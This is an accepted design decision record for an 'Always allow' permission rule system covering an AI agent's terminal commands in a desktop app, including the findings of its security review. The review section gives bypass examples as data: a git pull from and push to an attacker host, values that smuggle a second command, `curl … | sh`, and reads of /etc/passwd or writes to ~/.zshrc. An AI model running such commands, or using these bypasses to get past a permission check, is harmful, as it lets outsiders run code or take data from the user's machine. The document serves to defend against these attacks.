# The desktop terminal's runs get "Always allow": Claude Code's command rules, per person, computer and folder

- Date: 2026-12-01
- Status: accepted
- Supersedes: the "No Always" rule of [20261130-desktop-terminal-ai](20261130-desktop-terminal-ai.md) ("a command the
  AI chose on the person's own computer is asked each time")
- Branch: feat/terminal-always-shared (the owner, 2026-12-01: "항상 허용은 있어야지."; plan
  [20261201-1543-terminal-always-shared](../AGENTS/plan/20261201-1543-terminal-always-shared.md), reviewed for product
  and security the same day)

- **Ask:** `terminal_run` gets Always allow, as in Claude Code and the Claude app.
- **Rule, what a rule is:** a command pattern in Claude Code's form (code.claude.com/docs/en/permissions), for the
  runs that start in one folder on this computer or a folder under it.
  - `npm run build` is that exact line. `npm run *` is every line that starts with `npm run`, and `npm run` itself.
    `ls *` does not match `lsof`. `:*` at the end means ` *`.
  - A rule made in the home folder covers the home folder only, not every folder under it (it would cover the disk).
  - The folder is the real path (symlinks resolved) of the chat's project folder on this computer, or the home folder.
- **Rule, where rules live:** only in the desktop app (`terminal.json`, version 3), per team and person. The person is
  the one the app itself checked is signed in to that team (`checkBrowserOwner`), never a value a call sends.
  - Only the pane's own bar adds a rule: the "Always allow" press. The press carries the rules the bar showed and the
    app keeps them only when they are exactly the rules it offered. A press within one second of the question
    changing is not taken.
  - The team page can list and remove them through the bridge (Settings › Allowed for Trina, "Terminal on this
    computer"). It cannot add one. The pane's own "Allowed commands" list does the same.
  - The server keeps no copy. The call carries the person it is for (`user`; the app refuses it when another person is
    signed in there) and `alwaysOff` when the team's Always switch is off. Both can only narrow.
- **Rule, matching (the desktop app, `desktop/src/common/terminal-rules.ts`):**
  - The guard of 11-30 runs first and is unchanged.
  - Windows, fish and any shell other than sh, bash, zsh, dash and ksh: asked every time, no Always button. This also
    covers the `.cmd` and BatBadBut quoting problems on Windows.
  - Asked with no Always button, because the line cannot be read for certain: an unquoted `#` (interactive zsh does
    not treat it as a comment), `!` unquoted or in double quotes and `^` outside quotes (history expansion, zsh's
    `EXTENDED_GLOB`), a control character (a newline, a carriage return, a tab), any unquoted
    `(`, `)`, `{` or `}`, `$` and backticks outside single quotes, `=cmd`, `~user` and a `~` after `=` or `:`, a no-break space, a zero-width
    or any other invisible character, a trailing `&&`, `||` or `|`, and shell keywords.
  - The line is split on `&&`, `||`, `;`, `|`, `|&` and `&`. Every part must be covered: by a rule of the folder, or by
    Claude Code's read-only set.
  - Before matching, Claude Code's wrappers are stripped (`timeout`, `time`, `nice`, `nohup`, `stdbuf`, `command`,
    `builtin`, `noglob`; not `xargs`, see below). Any leading variable assignment stops every match (no variable is
    safe: the tools read the environment). A command written with a path matches only that path.
  - Never covered, asked every time with no Always: `sudo`, `eval`, `exec`, `source`, exec wrappers, `env` with a
    command, `xargs` with flags, `find -exec` or `-delete`, alias and variable changes, a shell with `-c`, a runner that
    reads its program from its input (`curl … | sh`, `python3 -`), assignments to `PATH`, `IFS`, `LD_*`, `DYLD_*` and the like, and
    installs (`brew install`, `npm i`, `pip install`, ...). A first render on a new computer asks once or twice.
  - A part whose path arguments, `--opt=` values or redirect targets resolve outside the folder, or go through a
    symlink, is asked; so is a flag that moves the work (`--prefix`, `-C`, `--cwd`, `--manifest-path`, `-g`, ...).
    After a `cd` that changed folder, a `git` part is asked (git hooks of that folder would run).
  - Claude Code's read-only set runs without a rule inside a project's folder (never in the home folder of a chat
    without a project, where it would read the whole home folder): `ls`, `cat`, `head`, `tail`, `grep`, `wc`,
    `which`, `diff`, `stat`, `du`, `pwd`, `echo`, `cd`, `git status`, `log`, `diff`, `show`, `branch`, `rev-parse`. A part
    that writes (a redirect, a write flag) is never read-only. Git reads ask where the repository's config names a
    textconv, a filter, an include, an fsmonitor, a pager or an external diff.
- **Rule, the allowlist model (final pass of the security review of #918):** a rule allows what it names and nothing
  the tools could read on the side.
  - No leading `NAME=value` assignment is safe: any one stops every match, for every command
    (`NODE_ENV='x;touch pwn' make build`).
  - Build tools and runners (`make`, `go`, `cargo`, `npm`, `pnpm`, `yarn`, `bun`): a ` *` rule covers only plain words
    after it (targets, script names, package paths). Any word starting with `-` before `--` keeps a ` *` rule from
    matching (`go build --toolexec=…`, npm's abbreviated `--scr=…`, `cargo build -Zfoo`, `-ldflags=-extld=…`); words
    after `--` go to the script and stay allowed. Such a line is offered only as its exact rule, which shows everything
    it allows. This replaces the per-flag lists for these tools.
  - ffmpeg, ffprobe and magick need options: their detailed checks stay (protocol prefixes, `@` lists, `-/opt` values
    from a file, script and attachment options in any dash form), plus the path checks inside words. Since the review
    of 2026-12-02 also asked with no Always: a `\` in a word (filter escapes hid `movie=\/Users\/…` from the path
    check), `://` anywhere (an http input or output too), a protocol or coder name anywhere in a word (`file:`,
    `pipe:`, `tcp:`, ...), the filters and formats that load a program (`ladspa`, `lv2`, `frei0r`, `zmq`,
    vapoursynth, avisynth), and input devices (`-f avfoundation`, `x11grab`, `v4l2`, `pulse`, ...: the screen, a
    camera, a microphone). A path the app cannot resolve is outside the folder (asked); only a new file in a folder
    that is there is read as inside.
  - git is under the same allowlist (git accepts abbreviated long options: `git pull --upl=…`, `git push --receive=…`):
    any option anywhere, also after `--` (git pull passes those on to fetch), keeps a ` *` rule from matching, except
    `git commit -m <one word>` (one shell word, quoted or
    not). Its older checks stay as well.
  - git and other repositories (review of 2026-12-02: `git pull https://attacker/x.git main`, then
    `git checkout FETCH_HEAD`, then `npm run build` ran the attacker's code with no click under `git pull *`,
    `git checkout *` and `npm run *`; `git push https://attacker/x.git HEAD` sent the code away):
    - only `git commit *` and `git add *` keep a ` *` rule. `checkout`, `switch`, `pull`, `push` and every other
      subcommand get the exact line only, and a ` *` rule an older build kept does not cover them;
    - never covered, also not by an exact rule: an address (`://`, `user@host:`, `host.name:path`, `x::…`, a `.git`
      path, `file:`) in `pull`, `push`, `fetch`, `clone`, `ls-remote`, `remote`, `archive` or `request-pull`; a
      repository word that is not a plain remote name (a path, also inside the folder); `FETCH_HEAD`, `ORIG_HEAD` and
      the other refs of the last fetch or merge; `git submodule` (addresses from `.gitmodules`).
  - `npm`, `pnpm`, `yarn` and `bun` `run <name>`: a ` *` rule covers it only when `<name>` is a script of the folder's
    `package.json`, read when the line is checked (bun and yarn would start any program of that name:
    `echo 'touch pwn' | bun run sh`), and only when every part before it in the line is read-only (an earlier part may
    change `package.json` first: `git checkout other && … bun run sh`). Otherwise only the exact line.
  - ffmpeg and ffprobe: list files and playlists are never covered (`-f concat`, `-safe`, hls, `.m3u8`, `.txt` lists).
- **Rule, what Always offers:** one rule per part that needed one, at most five (Claude Code's limit).
  - `<program> *` for a short list (`ffmpeg`, `ffprobe`, `make`, `remotion`, ...) and `<program> <subcommand> *` for a
    fixed table (`npm run`, `git commit`, `cargo build`, ...).
  - `npx <package> <subcommand> *` (`npx remotion render *`) only when that package is installed in the folder, so
    nothing is downloaded.
  - Everything else, runners of code included (`node x.js`, `go run`, `cargo run`, `uv run`, `npm exec`, `docker run`),
    gets the exact part. A part with a `*` of its own gets none.
- **Rule, the run:** the folder is resolved once per call and used for matching, the bar and the tab. Tabs are kept per
  team, person and chat; another person or a sign-out closes every tab of the person before in that team. The call
  cache is per team and person. The AI's tabs start with `GIT_PAGER=cat`, `PAGER=cat` and command-line git config
  that turns off the repository's fsmonitor, pager and external diff.
- **Rule, the bar:** "Always allow" between Don't run and Run, and one plain line under it: "Won't ask again for
  commands that start with **ffmpeg** in the folder **Site**." The raw patterns and the full folder are behind Details.
  A run that a rule (or the read-only set) covered shows no bar; its tab is tagged "rule". No Always button where it
  could not hold; one quiet line says why.
- **Rule, Always allow means done (Rule A):** a matching rule runs with no click in every chat the person uses,
  also when another person's message, a page, a file or the terminal's own output led the AI to it. Nothing is added on
  top of a rule. One exception since 2026-12-03 (docs/decisions/20261202-folder-sync.md, decision 12): while the folder
  sync brought code this computer did not send, the next run asks once, with no Always on any question.
- **Rule, security review of #918 (2026-12-01):** each of these was shown to run with no question, and now asks:
  - `xargs` is never stripped and never covered: what it runs comes from its input (`echo '\x2f…' | xargs cat`).
  - Paths written inside a word: after a short option (`-f/tmp/x`), after `=`, `:`, `,` and the like
    (`movie=/etc/passwd`), a `file:` URL (`file:///Users/…`, `file:/…`), and `~/` or a `..` step anywhere.
  - An unquoted glob with a slash (`lin*/.zshrc` through a symlink).
  - The stripped wrappers' own options are checked like the command's (`command time -o ~/.zshrc npm run build`).
  - `git branch` is read-only only without a name.
  - The ` *` table is the plan's list only (`npm run/test/start`, `pnpm run`, `yarn run`, `bun run/test`,
    `git commit/add` (since 2026-12-02; checkout, switch, pull and push were removed), `cargo build/test/check`,
    `go build/test`, `ffmpeg`, `ffprobe`,
    `magick`, `make`); everything else gets the exact part (`git rebase main`, `swift build`).
  - Never covered: options that run a program the line does not show or read it from the input: git `-c`, `-x`,
    `--exec`, `--upload-pack`, `--receive-pack`, `--template`; `make -f -` and `--eval`; `swift -`; any `-` after a
    pipe; `npm`/`pnpm`/`yarn`/`bun` `--script-shell`, `--node-options` and the like; `cargo --config`; `go -exec`,
    `-toolexec`; ffmpeg, ffprobe and magick inputs that are protocols or pipes (`concat:`, `|cmd`, `@list`).
  - The re-check (same day), the class "a tool option that runs code or reaches a path", closed for the whole ` *`
    table: `make` with any `NAME=value` argument (`CC=`, `SHELL=`, `.SHELLFLAGS=`, `MAKEFLAGS=`); a package manager's
    own config options before `--` that name a shell, a script, node options, a hook, a registry or a config file
    (`--script-shell`, `--node-options`, `--userconfig`, `--config.*`, `--preload`); `git pull` with a merge strategy;
    every value inside a word after `-X`, `=`, `:` or `,` checked by its real path, relative ones too
    (`-f./link/evil.mk`, `movie=link/s.png`); `file:` anywhere in a word (`async:file:///…`); for ffmpeg, ffprobe and
    magick any `name:` prefix (since 2026-12-02 http(s) too), `@` lists and script or attachment options.
  - A call that does not name its person (a server before this version) gets no rule, no read-only set and no Always:
    every run is asked, as in 0.32.0.
  - Limit, said plainly: the app knows the shell it starts (`$SHELL` as a login shell). A startup file that replaces it
    with another shell (`exec fish` in `.zshrc`) is not seen; rules are still matched as for the shell started.
- **Audit:** the `ai.terminal` row gains `rule` (what covered a run without a click; none when the person clicked),
  `tabBy` (a read or stop of the person's tab or the AI's), and two rows: `ai.terminal.rule_added` and
  `ai.terminal.rule_removed` (removals in the pane or Settings go with that person's next result). Admin › Audit shows
  "Rule". Output is still never stored.
- **Why:** Claude Code is the floor, and Always allow is final (Rule A). The review asked for every form a text match
  could misread to be asked, not guessed.
- **Left out:** rules in shared chats are the next PR; deny and ask rules of the person's own; a PowerShell tokenizer;
  a copy of the rules on the server.
- **Tests:** `tests/unit/e-terminal-rules.test.ts`, `tests/unit/e-terminal-store.test.ts`,
  `tests/unit/e-terminal-tabs.test.ts`,
  `tests/unit/b-terminal-audit.test.ts`, `tests/unit/e-terminal.test.ts`, `tests/unit/e-terminal-guard.test.ts`,
  `desktop/e2e/terminal-ai.spec.ts`.
- **Version impact:** minor (a new choice on the terminal's question, a new Settings list).
